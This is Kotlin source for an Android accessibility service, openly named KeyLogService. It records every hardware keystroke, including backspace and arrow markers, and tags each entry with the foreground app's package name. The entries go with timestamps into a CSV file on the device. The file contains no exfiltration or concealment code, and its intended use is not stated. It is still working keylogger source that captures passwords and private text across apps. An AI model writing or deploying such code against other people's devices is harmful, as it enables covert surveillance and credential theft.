package com.keytee

import android.accessibilityservice.AccessibilityService
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent
import java.io.File
import java.io.FileOutputStream

class KeyLogService : AccessibilityService() {

    private val LOG_FILENAME = "key_events.csv" // Changed to CSV
    private lateinit var logFile: File
    
    // Buffering
    private val textBuffer = StringBuilder()
    private var currentPackage = "unknown"
    private var bufferStartTime = System.currentTimeMillis()

    override fun onServiceConnected() {
        super.onServiceConnected()
        logFile = File(filesDir, LOG_FILENAME)
        // Write CSV Header if file is new
        if (!logFile.exists() || logFile.length() == 0L) {
            appendLog("timestamp,package,content\n")
        }
        appendLog("${System.currentTimeMillis()},SYSTEM,SERVICE_STARTED\n")
    }

    override fun onKeyEvent(event: KeyEvent?): Boolean {
        event?.let {
            if (it.action == KeyEvent.ACTION_UP) {
                val code = it.keyCode
                
                // Handle Logic
                when (code) {
                    KeyEvent.KEYCODE_ENTER -> {
                        // Commit the buffer
                        flushBuffer()
                    }
                    KeyEvent.KEYCODE_DEL -> {
                        textBuffer.append("[BS]")
                    }
                    KeyEvent.KEYCODE_DPAD_LEFT -> {
                        textBuffer.append("[L]")
                    }
                    KeyEvent.KEYCODE_DPAD_RIGHT -> {
                        textBuffer.append("[R]")
                    }
                    KeyEvent.KEYCODE_DPAD_UP -> {
                        textBuffer.append("[U]")
                    }
                    KeyEvent.KEYCODE_DPAD_DOWN -> {
                        textBuffer.append("[D]")
                    }
                    else -> {
                        // Use getUnicodeChar to handle Shift/Caps state correctly
                        val unicode = it.getUnicodeChar(it.metaState)
                        if (unicode != 0) {
                             textBuffer.append(unicode.toChar())
                        }
                    }
                }
            }
        }
        return false 
    }

    private fun flushBuffer() {
        if (textBuffer.isNotEmpty()) {
            // Format: Timestamp, Package, "Content"
            // We use quotes around content to handle commas inside the text
            val content = textBuffer.toString().replace("\"", "\"\"") // Escape quotes
            val entry = "$bufferStartTime,$currentPackage,\"$content\"\n"
            appendLog(entry)
            
            // Reset
            textBuffer.clear()
            bufferStartTime = System.currentTimeMillis()
        }
    }

    // Detect App Switching
    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event?.let {
            if (it.eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                val newPackage = it.packageName?.toString() ?: "unknown"
                if (newPackage != currentPackage) {
                    // Flush previous app's buffer before switching
                    flushBuffer()
                    currentPackage = newPackage
                    // Update time for the new context
                    bufferStartTime = System.currentTimeMillis()
                }
            }
        }
    }

    private fun appendLog(text: String) {
        try {
            FileOutputStream(logFile, true).use { stream ->
                stream.write(text.toByteArray())
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    override fun onInterrupt() {
        flushBuffer()
    }
}